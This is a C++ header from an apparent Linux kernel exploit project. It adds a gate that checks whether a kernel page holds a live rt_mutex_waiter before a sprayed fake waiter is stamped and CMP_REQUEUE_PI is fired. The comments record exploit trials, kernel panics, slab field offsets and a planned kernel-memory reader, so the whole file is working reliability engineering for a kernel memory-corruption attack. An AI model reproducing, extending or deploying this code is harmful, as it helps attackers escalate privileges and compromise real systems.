#ifndef GHOSTLOCK_RACE_PREGATE_HPP
#define GHOSTLOCK_RACE_PREGATE_HPP

/* pass7.3 (DIAGNOSIS18): pre-stamp hot-page gate — the PRIMARY hotness signal.
 *
 * Every gate before this one read the node prio from the LOCAL spray buffer
 * (skb_buffer), but memory/payload_builder stamps its own template word
 * (kernel::FAKE_WAITER_PRIO = 140) into that buffer before any gate runs, so
 * the word is always our stamp and can never reflect what the kernel page
 * actually holds (trials 70/71: constant 0x8c across different kernel
 * addresses; trial 72: verdict SAFE -> fired CMP_REQUEUE_PI -> S9 panic on a
 * hot page). No prio-based check can detect hotness; only a read of the real
 * kernel page can. This module judges the node region of the believed page
 * BEFORE the template is stamped and before CMP_REQUEUE_PI:
 *
 *   HOT      - the page holds a live kernel rt_mutex_waiter (or our own stale
 *              stamp residue): veto the page, skip to the next candidate.
 *   COLD     - all fields zero/implausible (freed or never-used slab): proceed.
 *   READFAIL - the page could not be read: FAIL CLOSED (veto, treat as hot);
 *              never fire on a page we could not verify.
 *
 * The verdict function is pure over bytes + injected address ranges and is
 * host-testable (tests/pregate_test.cpp). The glue lives in
 * support/util.cpp prepare_kernel_page(), right after the collision-discovery
 * leak yields the page VA and before prepare_skb_payload() stamps; a veto
 * returns 0 so prepare_good_kernel_page() retries with a fresh spray within
 * the existing heap_prepare_max_attempts ceiling, then fails the route
 * attempt normally (clean failure, no reboot).
 *
 * DORMANCY (DIAGNOSIS18 §3): this tree has NO kernel-content read primitive.
 * kernelsnitch leaks ADDRESSES only (futex-wake timing + jhash arithmetic over
 * candidate VAs; DIAGNOSIS6 audit: "Neither reads content"); there are no
 * pagemap/kcore//dev/mem/process_vm_* users; tlb_probe is a mapped/unmapped
 * oracle; the victim 'M'/'C' verbs read procfs/getuid. Until a reader lands,
 * kPageReaderAvailable stays false, evaluate_node_region() reports
 * verified=false, and the glue logs verdict=UNVERIFIED action=proceed — the
 * trial-72 behavior is preserved. A strict fail-closed against a nonexistent
 * reader would skip EVERY page and the exploit would never fire again.
 * Flip the flag together with landing read_node_region(); everything else
 * (rule, vectors, log line, skip/fail-closed wiring) is already in place.
 *
 * Reader contract (when implemented): fill kNodeRegionBytes at the node VA
 * with the LIVE kernel rt_mutex_waiter layout of the running kernel — note
 * the offsets below mirror the STAMPED W0 waiter (support/util.cpp
 * prepare_skb_payload), while a profile with kernel::FAKE_WAITER_PRIO_OFF_SPLIT
 * places prio at 0x44 instead of 0x40; pin the offsets against kernel symbols
 * (pahole/DWARF of the exact release) before flipping the flag. Allocation-
 * free and syscall-free apart from the reader itself; the decision path adds
 * no globals and no owned resources.
 */

#include <cstddef>
#include <cstdint>

namespace ghostlock::race::pregate {

    /* Node region judged by the gate: +0x00..+0x48 of the fake_w0 node
     * (DIAGNOSIS18 §2): pc, right, left, task, lock, prio. */
    inline constexpr std::size_t kNodeRegionBytes = 0x48;

    /* Field offsets inside the node region — mirrors the W0 waiter layout
     * payload_builder stamps (tree_entry.rb_parent_color, rb_right, rb_left,
     * task, lock, prio). See the reader-contract caveat above for the
     * prio-split (0x44) profiles and the live-kernel layout question. */
    inline constexpr std::size_t kOffPc = 0x00;
    inline constexpr std::size_t kOffRight = 0x08;
    inline constexpr std::size_t kOffLeft = 0x10;
    inline constexpr std::size_t kOffTask = 0x30;
    inline constexpr std::size_t kOffLock = 0x38;
    inline constexpr std::size_t kOffPrio = 0x40;

    /* Plausible-live-prio ceiling (spec rule): real scheduler priorities sit
     * far below this; zero and freed-slab artifacts (e.g. the 0xFFFFFFFF
     * sentinel word) fall outside it. */
    inline constexpr std::uint32_t kMaxLivePrio = 1000;

    /* Injected address ranges — the glue passes the existing constants
     * (kernel::DIRECT_MAP_BASE / kernel::g_direct_map_end); tests inject their
     * own. Nothing here hardcodes a range. */
    struct Ranges final {
        std::uintptr_t direct_map_base = 0;
        std::uintptr_t direct_map_end = 0;
    };

    enum class Kind : std::uint8_t {
        Cold,     /* freed/never-used slab: proceed */
        Hot,      /* live kernel rt_mutex_waiter or stale stamp residue: veto */
        ReadFail, /* page unreadable: fail closed (veto) */
    };

    struct Verdict final {
        Kind kind = Kind::Cold;
        /* Which clause fired: "task"/"prio"/"lock", "read" for a failed read,
         * "-" when cold. Diagnostics only; the decision never parses it. */
        const char *field = "-";
        std::uint64_t task = 0;
        std::uint32_t prio = 0;
        std::uint64_t lock = 0;
    };

    /* Mirrors attack::in_direct_map (attack/ops.hpp) minus its diagnostic
     * GL_KERNEL_VBASE env branch: strict inequalities on both ends, ranges
     * injected by the caller. */
    [[nodiscard]] inline bool in_direct_map(std::uintptr_t v,
                                            Ranges ranges) noexcept {
        return v > ranges.direct_map_base && v < ranges.direct_map_end;
    }

    /* Little-endian byte loads assembled explicitly (device and host are both
     * LE; the shift/OR keeps it warning-free and endian-deterministic). */
    namespace detail {
        [[nodiscard]] inline std::uint64_t load_le(const unsigned char *bytes,
                                                   std::size_t off,
                                                   std::size_t n) noexcept {
            std::uint64_t x = 0;
            for (std::size_t i = n; i-- > 0;)
                x = (x << 8) | static_cast<std::uint64_t>(bytes[off + i]);
            return x;
        }
    } // namespace detail

    /* Pure verdict over the node-region bytes (spec rule, clause order pinned:
     * task, prio, lock — first matching clause names `field`).
     * bytes==nullptr or len<kNodeRegionBytes => ReadFail (fail closed). */
    [[nodiscard]] inline Verdict page_verdict(const unsigned char *bytes,
                                              std::size_t len,
                                              Ranges ranges) noexcept {
        Verdict v;
        if (bytes == nullptr || len < kNodeRegionBytes) {
            v.kind = Kind::ReadFail;
            v.field = "read";
            return v;
        }
        v.task = detail::load_le(bytes, kOffTask, sizeof(v.task));
        v.lock = detail::load_le(bytes, kOffLock, sizeof(v.lock));
        v.prio = static_cast<std::uint32_t>(detail::load_le(bytes, kOffPrio,
                                                            sizeof(v.prio)));
        /* A plausible kernel task pointer: nonzero and inside the direct map. */
        if (v.task != 0 && in_direct_map(v.task, ranges)) {
            v.kind = Kind::Hot;
            v.field = "task";
            return v;
        }
        /* A plausible live prio: nonzero and <= kMaxLivePrio (zero and
         * freed-slab artifacts like the sentinel word stay cold-side). */
        if (v.prio != 0 && v.prio <= kMaxLivePrio) {
            v.kind = Kind::Hot;
            v.field = "prio";
            return v;
        }
        /* A lock pointer inside the direct map. */
        if (v.lock != 0 && in_direct_map(v.lock, ranges)) {
            v.kind = Kind::Hot;
            v.field = "lock";
            return v;
        }
        v.kind = Kind::Cold;
        v.field = "-";
        return v;
    }

    /* Compile-time capability flag — see the dormancy note at the top of this
     * file. Flipping it to true REQUIRES the read_node_region() contract below
     * to be defined somewhere in the link (a missing definition turns the flip
     * into a link error by design). */
    inline constexpr bool kPageReaderAvailable = false;

    /* READER CONTRACT (DIAGNOSIS18 §3): copy kNodeRegionBytes live-kernel bytes
     * at the node region VA into out[0..kNodeRegionBytes); return false on any
     * read timeout / leak failure (the caller records ReadFail and vetoes fail
     * closed). Declaration-only while kPageReaderAvailable==false: the dormant
     * instantiation never emits a call. Offsets/layout caveat: see the
     * reader-contract note at the top of this file (prio split 0x40/0x44 and
     * the live-kernel layout question must be pinned against kernel symbols
     * before the flip). */
    bool read_node_region(std::uintptr_t page_va, unsigned char *out) noexcept;

    /* One page decision for the glue. verified==false means the gate is
     * dormant (no reader wired): the glue must log UNVERIFIED and PROCEED.
     * veto() is the single decision expression: only a VERIFIED non-Cold
     * verdict skips the page. */
    struct Decision final {
        bool verified = false;
        Verdict verdict;

        [[nodiscard]] bool veto() const noexcept {
            return verified && verdict.kind != Kind::Cold;
        }
    };

    namespace detail {
        /* Template so the dormant instantiation (Reader=false) never emits a
         * reference to read_node_region: a plain constexpr-if would still
         * COMPILE the taken-false branch outside a template context. Flipping
         * kPageReaderAvailable therefore requires read_node_region(page_va,
         * out) -> bool to exist (false on any read timeout/leak failure; the
         * caller then records ReadFail and vetoes fail-closed). */
        template <bool Reader>
        [[nodiscard]] inline Decision evaluate_node_region_impl(
                std::uintptr_t node_va, Ranges ranges) noexcept {
            (void) node_va;
            (void) ranges;
            Decision d;
            if constexpr (Reader) {
                unsigned char buf[kNodeRegionBytes];
                d.verified = true;
                d.verdict = read_node_region(node_va, buf)
                                    ? page_verdict(buf, sizeof(buf), ranges)
                                    : Verdict{Kind::ReadFail, "read", 0, 0, 0};
            }
            return d;
        }
    } // namespace detail

    /* Reads the node region at node_va through the (future) reader and applies
     * page_verdict. Dormant until kPageReaderAvailable flips: returns
     * Decision{verified=false}, which never vetoes (trial-72 behavior kept). */
    [[nodiscard]] inline Decision evaluate_node_region(std::uintptr_t node_va,
                                                       Ranges ranges) noexcept {
        return detail::evaluate_node_region_impl<kPageReaderAvailable>(
                node_va, ranges);
    }

} // namespace ghostlock::race::pregate

#endif /* GHOSTLOCK_RACE_PREGATE_HPP */